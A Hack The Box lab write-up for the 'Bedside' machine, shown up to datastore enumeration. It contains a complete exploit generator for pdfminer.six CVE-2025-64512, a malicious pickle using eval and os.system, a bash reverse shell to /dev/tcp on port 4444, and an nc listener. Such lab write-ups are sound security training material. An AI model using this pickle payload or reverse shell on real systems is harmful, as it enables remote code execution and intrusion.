---
Category: HTB/Machines/Linux
tags:
  - HTB
  - Machine
  - Linux
  - Medium
  - VirtualHosts
  - VHOST
  - CVE-2025-64512
  - pdfminersix
  - CVE-2025-59341
  - esmsh
  - Container
  - LocalFileInclusion
  - LFI
  - PyTorch
  - MONAI
  - Checkpoint
  - CheckpointPoisoning
  - UnsecureDeserialization
---

![](images/Bedside.png)

## Table of Contents

- [Summary](#Summary)
- [Reconnaissance](#Reconnaissance)
    - [Port Scanning](#Port-Scanning)
    - [Enumeration of Port 80/TCP](#Enumeration-of-Port-80TCP)
    - [Virtual Host (VHOST) Enumeration](#Virtual-Host-VHOST-Enumeration)
    - [Enumeration of Subdomain research.bedsite.htb](#Enumeration-of-Subdomain-researchbedsitehtb)
        - [Research Portal Fingerprinting](#Research-Portal-Fingerprinting)
        - [Directory and Asset Discovery](#Directory-and-Asset-Discovery)
- [Initial Access](#Initial-Access)
    - [CVE-2025-64512: pdfminer.six Remote Code Execution (RCE)](#CVE-2025-64512-pdfminersix-Remote-Code-Execution-RCE)
    - [Crafting the Malicious CMap and Pickle Payload](#Crafting-the-Malicious-CMap-and-Pickle-Payload)
    - [Triggering the pdfminer.six Payload](#Triggering-the-pdfminersix-Payload)
    - [Reverse Shell as datawrangler](#Reverse-Shell-as-datawrangler)
- [Enumeration (datawrangler)](#Enumeration-datawrangler)
    - [Container Context and Local Users](#Container-Context-and-Local-Users)
    - [PDF Watcher Source Code Analysis](#PDF-Watcher-Source-Code-Analysis)
    - [Datastore Enumeration](#Datastore-Enumeration)
    - [Internal esm.sh Development Server](#Internal-esmsh-Development-Server)
- [Privilege Escalation to developer](#Privilege-Escalation-to-developer)
    - [CVE-2025-59341: esm.sh Local File Inclusion (LFI)](#CVE-2025-59341-esmsh-Local-File-Inclusion-LFI)
    - [Leaking the developer SSH Private Key](#Leaking-the-developer-SSH-Private-Key)
    - [SSH Access as developer](#SSH-Access-as-developer)
- [user.txt](#usertxt)
- [Enumeration (developer)](#Enumeration-developer)
    - [Sudo Privileges](#Sudo-Privileges)
    - [Trainer Source Code Analysis](#Trainer-Source-Code-Analysis)
    - [Checkpoint Loading Behavior](#Checkpoint-Loading-Behavior)
    - [Writable Datastore Paths](#Writable-Datastore-Paths)
- [Privilege Escalation to root](#Privilege-Escalation-to-root)
    - [Unsafe PyTorch Checkpoint Deserialization](#Unsafe-PyTorch-Checkpoint-Deserialization)
    - [Preparing Trainer Input Data](#Preparing-Trainer-Input-Data)
    - [Building a Malicious Checkpoint](#Building-a-Malicious-Checkpoint)
    - [Placing the Checkpoint from the Container Context](#Placing-the-Checkpoint-from-the-Container-Context)
    - [Failed SUID Bash Attempt on nosuid /tmp](#Failed-SUID-Bash-Attempt-on-nosuid-tmp)
    - [Moving the SUID Bash Target to /usr/local/bin](#Moving-the-SUID-Bash-Target-to-usrlocalbin)
- [root.txt](#roottxt)

## Summary

Initial enumeration identifies `SSH` on `22/TCP`, an Apache-hosted website on `80/TCP`, and a filtered service on `3000/TCP`. The main website redirects to `bedside.htb`, while virtual host enumeration reveals the additional subdomain `research.bedside.htb`. The research portal accepts several medical and image-related file formats, supports archive uploads and exposes the `X-Powered-By: pdfminer.six` header.

The research portal processes uploaded PDF files with `pdfminer.six`. A crafted PDF can reference an external CMap name that causes `pdfminer.six` to load a corresponding compressed pickle file. By first uploading a malicious `.pickle.gz` file and then uploading a PDF that points to it through the CMap path, unsafe pickle deserialization is reached and arbitrary code execution is obtained as the `datawrangler` user inside the data-wrangling container.

Enumeration as `datawrangler` reveals the PDF watcher source code, a shared `/datastore` directory and an internal development server on `127.0.0.1:3000` built with `esm.sh`. The local service is vulnerable to `Local File Inclusion` (`LFI`) through path traversal. This allows reading `/etc/passwd`, identifying the host user `developer`, and leaking the private SSH key from `/home/developer/.ssh/id_rsa`. With that key, SSH access as `developer` is possible.

The `developer` user can run `/opt/trainer/bedside_trainer.py` as `root` through `sudo` without a password. Source code review shows that the trainer automatically loads the newest `.pt` file from `/datastore/checkpoints` with MONAI's `CheckpointLoader`, which internally calls `torch.load(..., weights_only=False)`. Because `/datastore/checkpoints` is writable from the `datawrangler` context, a malicious PyTorch checkpoint can be placed there and loaded by the root-executed trainer. The first SUID Bash attempt writes to `/tmp`, but `/tmp` is mounted with `nosuid`, so the SUID bit is ignored. Repeating the payload with `/usr/local/bin/rootbash` creates a working SUID Bash binary and results in a root shell.

## Reconnaissance

### Port Scanning

We started with a standard service scan to identify the externally reachable services. The first scan showed `SSH` and an HTTP service, and the HTTP title disclosed that the application expected the hostname `bedside.htb`.

```shell
┌──(kali㉿kali)-[~]
└─$ sudo nmap -sC -sV 10.129.248.191                       
[sudo] password for kali: 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-18 21:02 +0200
Nmap scan report for 10.129.248.191
Host is up (0.018s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE    SERVICE VERSION
22/tcp   open     ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp   open     http    Apache httpd 2.4.68
|_http-title: Did not follow redirect to http://bedside.htb/
|_http-server-header: Apache/2.4.68 (Debian)
3000/tcp filtered ppp
Service Info: Host: default; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 10.32 seconds
```

The filtered `3000/TCP` port was noted because it suggested an internal or firewall-restricted service. This became relevant later after obtaining a shell, where the service could be reached locally.

The hostname from the redirect was added to `/etc/hosts` so requests would use the expected `Host` header.

```shell
┌──(kali㉿kali)-[~]
└─$ cat /etc/hosts           
127.0.0.1       localhost
127.0.1.1       kali
10.129.248.191  bedside.htb
```

### Enumeration of Port 80/TCP

The web service was inspected next. `WhatWeb` identified an Apache-hosted clinic website and disclosed the contact email address from the page content.

- [http://bedside.htb/](http://bedside.htb/)

```shell
┌──(kali㉿kali)-[~]
└─$ whatweb http://bedside.htb/  
http://bedside.htb/ [200 OK] Apache[2.4.68], Country[RESERVED][ZZ], Email[contact@bedside.htb], HTML5, HTTPServer[Debian Linux][Apache/2.4.68 (Debian)], IP[10.129.248.191], Title[Bedside Clinic - bedside.htb]
```

![](images/2026-07-18_21-05_80_website.png)

The visible site did not immediately expose authentication functionality, so the next step was to search for additional virtual hosts under the same domain.

### Virtual Host (VHOST) Enumeration

Virtual host enumeration identified an additional application under `research.bedside.htb`. The filter on response words removed the default site from the result set and highlighted responses that differed from the base virtual host.

```shell
┌──(kali㉿kali)-[~]
└─$ ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/namelist.txt -H "Host: FUZZ.bedside.htb" -u http://bedside.htb/ --fw 21

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://bedside.htb/
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/DNS/namelist.txt
 :: Header           : Host: FUZZ.bedside.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response words: 21
________________________________________________

research                [Status: 200, Size: 3152, Words: 313, Lines: 80, Duration: 16ms]
:: Progress: [151265/151265] :: Job [1/1] :: 2222 req/sec :: Duration: [0:00:58] :: Errors: 0 ::
```

```shell
┌──(kali㉿kali)-[~]
└─$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
10.129.248.191  bedside.htb
10.129.248.191  research.bedside.htb
```

### Enumeration of Subdomain research.bedsite.htb

#### Research Portal Fingerprinting

The discovered research subdomain hosted an upload portal. The `X-Powered-By` header was the key finding here because it disclosed `pdfminer.six`, which indicated that uploaded PDF files were likely parsed server-side.

- [http://research.bedside.htb/](http://research.bedside.htb/)

```shell
┌──(kali㉿kali)-[~]
└─$ whatweb http://research.bedside.htb/
http://research.bedside.htb/ [200 OK] Apache[2.4.68], Country[RESERVED][ZZ], HTML5, HTTPServer[Debian Linux][Apache/2.4.68 (Debian)], IP[10.129.248.191], Title[Bedside Research Portal - research.bedside.htb], X-Powered-By[pdfminer.six]
```

![](images/2026-07-18_21-08_80_subdomain_upload_form.png)

The upload form disclosed the accepted file types and explicitly mentioned archive uploads. This was important because it expanded the possible upload surface beyond standalone PDFs and images.

```shell
**Important Notice:** Please only upload files in the accepted formats: _jpeg, jpg, png, bmp, tiff, dcm, pdf._ Unauthorized access or misuse of this portal is strictly prohibited.

_Collections can be uploaded as archives._
```

#### Directory and Asset Discovery

Directory enumeration confirmed that uploads were stored under `/uploads`, but directory listing was denied. Even without listing enabled, knowing the upload path allowed us to test whether uploaded payload files could be fetched back directly.

```shell
┌──(kali㉿kali)-[~]
└─$ dirsearch -u http://research.bedside.htb/

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: php, aspx, jsp, html, js | HTTP method: GET | Threads: 25 | Wordlist size: 11460

Output File: /home/kali/reports/http_research.bedside.htb/__26-07-18_21-23-25.txt

Target: http://research.bedside.htb/

[21:23:25] Starting: 
[21:23:28] 403 -  325B  - /.ht_wsr.txt                                      
[21:23:28] 403 -  325B  - /.htaccess.bak1                                   
[21:23:28] 403 -  325B  - /.htaccess.orig                                   
[21:23:28] 403 -  325B  - /.htaccess.save                                   
[21:23:28] 403 -  325B  - /.htaccess.sample                                 
[21:23:28] 403 -  325B  - /.htaccess_extra
[21:23:28] 403 -  325B  - /.htaccess_sc                                     
[21:23:28] 403 -  325B  - /.htaccess_orig
[21:23:28] 403 -  325B  - /.htaccessBAK
[21:23:28] 403 -  325B  - /.htaccessOLD2
[21:23:28] 403 -  325B  - /.htaccessOLD                                     
[21:23:28] 403 -  325B  - /.htm
[21:23:28] 403 -  325B  - /.html                                            
[21:23:28] 403 -  325B  - /.htpasswd_test                                   
[21:23:28] 403 -  325B  - /.htpasswds
[21:23:28] 403 -  325B  - /.httr-oauth                                      
[21:23:48] 301 -  373B  - /javascript  ->  http://research.bedside.htb/javascript/
[21:23:58] 403 -  325B  - /server-status/                                   
[21:23:58] 403 -  325B  - /server-status
[21:24:04] 403 -  325B  - /uploads/                                         
[21:24:04] 301 -  370B  - /uploads  ->  http://research.bedside.htb/uploads/
[21:24:04] 403 -  325B  - /uploads/affwp-debug.log                          
                                                                             
Task Completed
```

## Initial Access

### CVE-2025-64512: pdfminer.six Remote Code Execution (RCE)

The research portal accepted PDFs and disclosed `pdfminer.six`, so the next step was to understand how uploaded PDF files were processed. A normal image upload request showed the application flow and confirmed that the same endpoint handled multipart file uploads.

```shell
POST / HTTP/1.1
Host: research.bedside.htb
Content-Length: 14384684
Cache-Control: max-age=0
Accept-Language: en-US,en;q=0.9
Origin: http://research.bedside.htb
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryvtyXBAB9sUj3BA2y
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://research.bedside.htb/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

------WebKitFormBoundaryvtyXBAB9sUj3BA2y
Content-Disposition: form-data; name="uploadFile"; filename="cat.jpg"
Content-Type: image/jpeg
<--- CUT FOR BREVITY --->
```

```shell
HTTP/1.1 200 OK
Date: Sat, 18 Jul 2026 19:14:37 GMT
Server: Apache/2.4.68 (Debian)
X-Powered-By: pdfminer.six
Vary: Accept-Encoding
Content-Length: 3152
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8


<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Bedside Research Portal - research.bedside.htb</title>
<--- CUT FOR BREVITY --->
```

The advisory for `CVE-2025-64512` described unsafe loading of compressed pickle-based CMap cache files in `pdfminer.six`.

- [https://github.com/advisories/GHSA-wf5f-4jwr-ppcp](https://github.com/advisories/GHSA-wf5f-4jwr-ppcp)

### Crafting the Malicious CMap and Pickle Payload

The exploit relied on two files. First, a gzip-compressed pickle file was uploaded to the application. Second, a crafted PDF referenced a CMap name that resolved to the uploaded pickle file. When `pdfminer.six` processed the PDF, it attempted to load the referenced CMap and deserialized the corresponding `.pickle.gz` file.

The malicious pickle used `__reduce__()` to return `eval` with an expression that executed an operating system command and then returned a dictionary shaped like a valid CMap payload. This mattered because the application expected parsing to continue after loading the CMap, so the exploit needed to satisfy the loader's expected return structure instead of only executing a command.

```python
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ cat generator.py 
#!/usr/bin/env python3

import gzip
import os
import pickle
import sys
from pathlib import Path


PICKLE_FILENAME = "bedside.pickle.gz"

CANDIDATE_PATHS = {
    "proc-cwd-uploads": "/proc/self/cwd/uploads/bedside",
    "proc-cwd": "/proc/self/cwd/bedside",
    "var-www-html": "/var/www/html/uploads/bedside",
    "var-www-research": "/var/www/research/uploads/bedside",
    "var-www-research-vhost": "/var/www/research.bedside.htb/uploads/bedside",
    "var-www-bedside": "/var/www/bedside/uploads/bedside",
    "srv-www-research": "/srv/www/research/uploads/bedside",
    "app": "/app/uploads/bedside",
    "opt-bedside": "/opt/bedside/uploads/bedside",
}


class Payload:
    def __init__(self, command: str):
        self.command = command

    def __reduce__(self):
        # Execute the command and return a dictionary in the format expected
        # by pdfminer.six's CMap loader.
        expression = (
            f"(__import__('os').system({self.command!r}), "
            "{'CODE2CID': {}, 'IS_VERTICAL': False})[1]"
        )

        return eval, (expression,)


def create_pickle(command: str) -> None:
    payload = pickle.dumps(Payload(command), protocol=4)

    with gzip.open(PICKLE_FILENAME, "wb") as handle:
        handle.write(payload)


def encode_pdf_name(value: str) -> str:
    encoded = []

    for byte in value.encode():
        character = chr(byte)

        if (
            33 <= byte <= 126
            and character not in "()<>[]{}/%#"
        ):
            encoded.append(character)
        else:
            encoded.append(f"#{byte:02X}")

    return "".join(encoded)


def create_pdf(output_path: Path, cmap_path: str) -> None:
    encoded_cmap = encode_pdf_name(cmap_path)

    stream = (
        b"BT\n"
        b"/F1 12 Tf\n"
        b"100 700 Td\n"
        b"(Bedside Research Collection) Tj\n"
        b"ET\n"
    )

    objects = [
        b"<< /Type /Catalog /Pages 2 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        (
            b"<< /Type /Page /Parent 2 0 R "
            b"/MediaBox [0 0 612 792] "
            b"/Contents 4 0 R "
            b"/Resources << /Font << /F1 5 0 R >> >> >>"
        ),
        (
            f"<< /Length {len(stream)} >>\nstream\n".encode()
            + stream
            + b"endstream"
        ),
        (
            b"<< /Type /Font "
            b"/Subtype /Type0 "
            b"/BaseFont /BedsideFont-Identity-H "
            + f"/Encoding /{encoded_cmap} ".encode()
            + b"/DescendantFonts [6 0 R] >>"
        ),
        (
            b"<< /Type /Font "
            b"/Subtype /CIDFontType2 "
            b"/BaseFont /BedsideFont "
            b"/CIDSystemInfo << "
            b"/Registry (Adobe) "
            b"/Ordering (Identity) "
            b"/Supplement 0 "
            b">> "
            b"/FontDescriptor 7 0 R >>"
        ),
        (
            b"<< /Type /FontDescriptor "
            b"/FontName /BedsideFont "
            b"/Flags 4 "
            b"/FontBBox [-1000 -1000 1000 1000] "
            b"/ItalicAngle 0 "
            b"/Ascent 1000 "
            b"/Descent -200 "
            b"/CapHeight 800 "
            b"/StemV 80 >>"
        ),
    ]

    document = bytearray(b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n")
    offsets = [0]

    for object_number, object_data in enumerate(objects, start=1):
        offsets.append(len(document))
        document.extend(f"{object_number} 0 obj\n".encode())
        document.extend(object_data)
        document.extend(b"\nendobj\n")

    xref_offset = len(document)

    document.extend(f"xref\n0 {len(objects) + 1}\n".encode())
    document.extend(b"0000000000 65535 f \n")

    for offset in offsets[1:]:
        document.extend(f"{offset:010d} 00000 n \n".encode())

    document.extend(
        (
            f"trailer\n"
            f"<< /Size {len(objects) + 1} /Root 1 0 R >>\n"
            f"startxref\n"
            f"{xref_offset}\n"
            f"%%EOF\n"
        ).encode()
    )

    output_path.write_bytes(document)


def main() -> None:
    if len(sys.argv) != 2:
        print(f"Usage: {sys.argv[0]} '<command>'", file=sys.stderr)
        sys.exit(1)

    command = sys.argv[1]
    output_directory = Path("candidate-pdfs")
    output_directory.mkdir(exist_ok=True)

    create_pickle(command)

    for name, cmap_path in CANDIDATE_PATHS.items():
        output_path = output_directory / f"exploit-{name}.pdf"
        create_pdf(output_path, cmap_path)

        print(f"[+] {output_path}")
        print(f"    CMap: {cmap_path}")
        print(f"    File: {cmap_path}.pickle.gz")

    print(f"[+] {PICKLE_FILENAME}")


if __name__ == "__main__":
    main()
```

The generator created several candidate PDFs because the exact server-side upload path was not known from outside. Each candidate used a different absolute CMap path, while all of them expected the same `bedside.pickle.gz` payload name.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ python3 generator.py "/bin/bash -c 'bash -i >& /dev/tcp/10.10.16.240/4444 0>&1'" 
[+] candidate-pdfs/exploit-proc-cwd-uploads.pdf
    CMap: /proc/self/cwd/uploads/bedside
    File: /proc/self/cwd/uploads/bedside.pickle.gz
[+] candidate-pdfs/exploit-proc-cwd.pdf
    CMap: /proc/self/cwd/bedside
    File: /proc/self/cwd/bedside.pickle.gz
[+] candidate-pdfs/exploit-var-www-html.pdf
    CMap: /var/www/html/uploads/bedside
    File: /var/www/html/uploads/bedside.pickle.gz
[+] candidate-pdfs/exploit-var-www-research.pdf
    CMap: /var/www/research/uploads/bedside
    File: /var/www/research/uploads/bedside.pickle.gz
[+] candidate-pdfs/exploit-var-www-research-vhost.pdf
    CMap: /var/www/research.bedside.htb/uploads/bedside
    File: /var/www/research.bedside.htb/uploads/bedside.pickle.gz
[+] candidate-pdfs/exploit-var-www-bedside.pdf
    CMap: /var/www/bedside/uploads/bedside
    File: /var/www/bedside/uploads/bedside.pickle.gz
[+] candidate-pdfs/exploit-srv-www-research.pdf
    CMap: /srv/www/research/uploads/bedside
    File: /srv/www/research/uploads/bedside.pickle.gz
[+] candidate-pdfs/exploit-app.pdf
    CMap: /app/uploads/bedside
    File: /app/uploads/bedside.pickle.gz
[+] candidate-pdfs/exploit-opt-bedside.pdf
    CMap: /opt/bedside/uploads/bedside
    File: /opt/bedside/uploads/bedside.pickle.gz
[+] bedside.pickle.gz
```

The generated output contained the compressed pickle payload and a set of PDFs that each referenced a different candidate CMap location.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ ls -la
total 12
drwxrwxr-x 1 kali kali   86 Jul 18 21:37 .
drwxrwxr-x 1 kali kali   56 Jul 18 21:23 ..
-rw-rw-r-- 1 kali kali  190 Jul 18 21:37 bedside.pickle.gz
drwxrwxr-x 1 kali kali  454 Jul 18 21:37 candidate-pdfs
-rw-rw-r-- 1 kali kali 4652 Jul 18 21:34 generator.py
```

The pickle payload was uploaded first so it existed on disk before any PDF attempted to reference it.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ curl -sS -F 'uploadFile=@bedside.pickle.gz;type=application/gzip' http://research.bedside.htb/ -o /dev/null
```

The response confirmed that the uploaded pickle was reachable under `/uploads/bedside.pickle.gz`. From here, the crafted PDFs were uploaded one by one until one of the candidate CMap paths matched the real server-side location.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ curl -fsSI http://research.bedside.htb/uploads/bedside.pickle.gz
HTTP/1.1 200 OK
Date: Sat, 18 Jul 2026 19:42:23 GMT
Server: Apache/2.4.68 (Debian)
Last-Modified: Sat, 18 Jul 2026 19:42:16 GMT
ETag: "be-656e7dedee771"
Accept-Ranges: bytes
Content-Length: 190
Content-Type: application/x-gzip
```

### Triggering the pdfminer.six Payload

The successful PDF caused `pdfminer.six` to resolve the referenced CMap, load the uploaded compressed pickle and execute the reverse shell command.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ for file in candidate-pdfs/*.pdf; do
    echo "[+] Uploading: $file"
    curl -sS \
      -F "uploadFile=@${file};type=application/pdf" \
      http://research.bedside.htb/ \
      -o /dev/null
    sleep 2
done
[+] Uploading: candidate-pdfs/exploit-app.pdf
[+] Uploading: candidate-pdfs/exploit-opt-bedside.pdf
[+] Uploading: candidate-pdfs/exploit-proc-cwd.pdf
[+] Uploading: candidate-pdfs/exploit-proc-cwd-uploads.pdf
[+] Uploading: candidate-pdfs/exploit-srv-www-research.pdf
[+] Uploading: candidate-pdfs/exploit-var-www-bedside.pdf
[+] Uploading: candidate-pdfs/exploit-var-www-html.pdf
[+] Uploading: candidate-pdfs/exploit-var-www-research.pdf
[+] Uploading: candidate-pdfs/exploit-var-www-research-vhost.pdf
```

- [http://research.bedside.htb/uploads/exploit-absolute.pdf](http://research.bedside.htb/uploads/exploit-absolute.pdf)

### Reverse Shell as datawrangler

The reverse shell connected back as `datawrangler`, confirming code execution inside the data-wrangling application environment.

```shell
┌──(kali㉿kali)-[/mnt/…/notes/HTB/Machines/Bedside]
└─$ nc -lnvp 4444
listening on [any] 4444 ...
connect to [10.10.16.240] from (UNKNOWN) [10.129.248.191] 42296
datawrangler@data-wrangler:/app$
```

The shell was upgraded with a Python PTY and terminal dimensions were adjusted for interactive enumeration.

```shell
datawrangler@data-wrangler:/app$ python3 -c 'import pty;pty.spawn("/bin/bash")'
python3 -c 'import pty;pty.spawn("/bin/bash")'
datawrangler@data-wrangler:/app$ ^Z
zsh: suspended  nc -lnvp 4444
                                                                                                                                                                                                                                                                                                                                                                                                                                          
┌──(kali㉿kali)-[/mnt/…/notes/HTB/Machines/Bedside]
└─$ stty raw -echo;fg 
[1]  + continued  nc -lnvp 4444

datawrangler@data-wrangler:/app$ 
datawrangler@data-wrangler:/app$ export XTERM=xterm
datawrangler@data-wrangler:/app$
datawrangler@data-wrangler:/app$ stty rows 400 cols 400
datawrangler@data-wrangler:/app$
```

## Enumeration (datawrangler)

### Container Context and Local Users

The shell landed as `datawrangler`, a low-privileged service account belonging to the `dataops` group.

```shell
datawrangler@data-wrangler:/app$ id
uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)
```

```shell
datawrangler@data-wrangler:/app$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
```

The filesystem layout revealed `.dockerenv`, confirming that the initial shell was inside a container. The writable `/datastore` directory was especially important because it was group-owned by `dataops` and later appeared again in the host-side trainer workflow.

```shell
datawrangler@data-wrangler:/app$ ls -la /
total 72
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 .
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 ..
-rwxr-xr-x   1 root         root       0 Nov 11  2025 .dockerenv
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 app
lrwxrwxrwx   1 root         root       7 Aug 24  2025 bin -> usr/bin
drwxr-xr-x   2 root         root    4096 Aug 24  2025 boot
drwxrwx---   8 datawrangler dataops 4096 Jul 13 13:00 datastore
drwxr-xr-x   5 root         root     360 Jul 18 19:01 dev
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 etc
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 home
lrwxrwxrwx   1 root         root       7 Aug 24  2025 lib -> usr/lib
lrwxrwxrwx   1 root         root       9 Aug 24  2025 lib64 -> usr/lib64
drwxr-xr-x   2 root         root    4096 Nov  3  2025 media
drwxr-xr-x   2 root         root    4096 Nov  3  2025 mnt
drwxr-xr-x   2 root         root    4096 Nov  3  2025 opt
dr-xr-xr-x 276 root         root       0 Jul 18 19:01 proc
drwx------   1 root         root    4096 Nov  4  2025 root
drwxr-xr-x   3 root         root    4096 Nov  3  2025 run
lrwxrwxrwx   1 root         root       8 Aug 24  2025 sbin -> usr/sbin
drwxr-xr-x   2 root         root    4096 Nov  3  2025 srv
dr-xr-xr-x  13 root         root       0 Jul 18 19:00 sys
drwxrwxrwt   1 root         root    4096 Jul 13 13:00 tmp
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 usr
drwxr-xr-x   1 root         root    4096 Jul 13 13:00 var
```

```shell
datawrangler@data-wrangler:/app$ ls -la
total 16
drwxr-xr-x 1 root root 4096 Jul 13 13:00 .
drwxr-xr-x 1 root root 4096 Jul 13 13:00 ..
-rw-rw-r-- 1 root root 2191 Nov 10  2025 pdf_watcher.py
-rw-rw-r-- 1 root root   23 Nov  9  2025 requirements.txt
```

### PDF Watcher Source Code Analysis

The application directory contained the PDF watcher used by the research portal. Reviewing it explained how uploaded PDFs were processed and why the `pdfminer.six` exploit triggered asynchronously after upload.

```shell
datawrangler@data-wrangler:/app$ cat pdf_watcher.py 
import subprocess
import glob
import os
import time
import sys
import uuid
import stat
from pathlib import Path

# Container paths
#UPLOAD_DIR = "/var/www/html/uploads"
UPLOAD_DIR = "/var/www/research.bedside.htb/uploads"
OUTPUT_DIR = "/datastore/staging"

TIMEOUT = 10
SLEEP_INTERVAL = 30

os.makedirs(OUTPUT_DIR, exist_ok=True)

def is_suspicious_filename(name: str) -> bool:
    if name.startswith("/") or ".." in name or name.startswith("-"):
        return True
    if any(ord(ch) < 32 for ch in name):
        return True
    return False

def process_pdf(pdf_path, randomized_name):
    filename = os.path.basename(pdf_path)

    reason = None

    # Basic filename check
    if is_suspicious_filename(filename):
        reason = "suspicious filename"
    # Reject symlinks
    else:
        st = os.lstat(pdf_path)
        if stat.S_ISLNK(st.st_mode):
            reason = "symlink"
        # Reject non-regular files
        elif not stat.S_ISREG(st.st_mode):
            reason = "non-regular file"

    if reason:
        print(f"[DEBUG] Skipping {filename}: {reason}")
        return

    output_file = os.path.join(OUTPUT_DIR, f"{randomized_name}.txt")

    try:
        subprocess.run(
            ["pdf2txt.py", pdf_path, "-o", output_file],
            timeout=TIMEOUT,
            check=True
        )
        print(f"Processed: {pdf_path} -> {output_file}")
    except subprocess.TimeoutExpired:
        print(f"Timeout expired for {pdf_path}, skipping...")
    except subprocess.CalledProcessError as e:
        print(f"Error processing {pdf_path}: {e}")
    except Exception as e:
        print(f"Unexpected error processing {pdf_path}: {e}")

def main():
    while True:
        pdf_files = glob.glob(os.path.join(UPLOAD_DIR, "*.pdf"))
        if not pdf_files:
            print("No PDF files found.")
            time.sleep(SLEEP_INTERVAL)
            continue

        for pdf_path in pdf_files:
            randomized_name = str(uuid.uuid4())
            process_pdf(pdf_path, randomized_name)

        time.sleep(SLEEP_INTERVAL)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("Shutting down...")
        sys.exit(0)
```

The watcher monitored `/var/www/research.bedside.htb/uploads` for `*.pdf` files every thirty seconds and processed each file with `pdf2txt.py`. It attempted to prevent simple filename attacks by rejecting absolute paths, `..`, symlinks and non-regular files, but those checks did not address the actual vulnerability. The exploit was not based on a dangerous filename; it abused how `pdfminer.six` resolved and deserialized CMap cache data while parsing the PDF content.

The output directory was `/datastore/staging`, which also confirmed that the container and the later training workflow shared the same `/datastore` tree.

### Datastore Enumeration

The datastore already contained `logs`, `raw`, `processed`, `staging`, `checkpoints` and `models` directories. The presence of `checkpoints` and `models` hinted that the environment was used for machine learning workflows, which later became relevant during the root escalation.

```shell
datawrangler@data-wrangler:/datastore$ find .
.
./logs
./raw
./processed
./staging
./staging/20a77d9b-b413-4a30-b012-6c156f8832a6.txt
./staging/18c98c77-3f57-493c-838c-476307971458.txt
./staging/8998c5dd-3403-4b63-b3c1-a2eb552786c5.txt
./staging/c056fa77-a122-4fc4-8d6f-b4b17751afee.txt
./staging/2bdb9ee6-fa20-4945-b21e-be8817251f96.txt
./staging/a5c85299-5c26-4a0c-8ceb-081c0acc2121.txt
./staging/9831ab28-07a9-4d3e-801e-f05ad1a367a6.txt
./staging/07720d57-09f4-4ede-83b1-3560e2e7c73c.txt
./staging/08dfccb7-4d4b-420c-8056-e7891ebc8e04.txt
./staging/77828759-b0cd-47c4-8b09-2dfdffdc2031.txt
./staging/0732cf33-cdf3-44c4-a0f6-d7062e7fce49.txt
./staging/5321280a-c596-4e84-afd8-ac5510227be3.txt
./staging/ba9bdda6-b82f-465c-b33a-a0d6e3c88295.txt
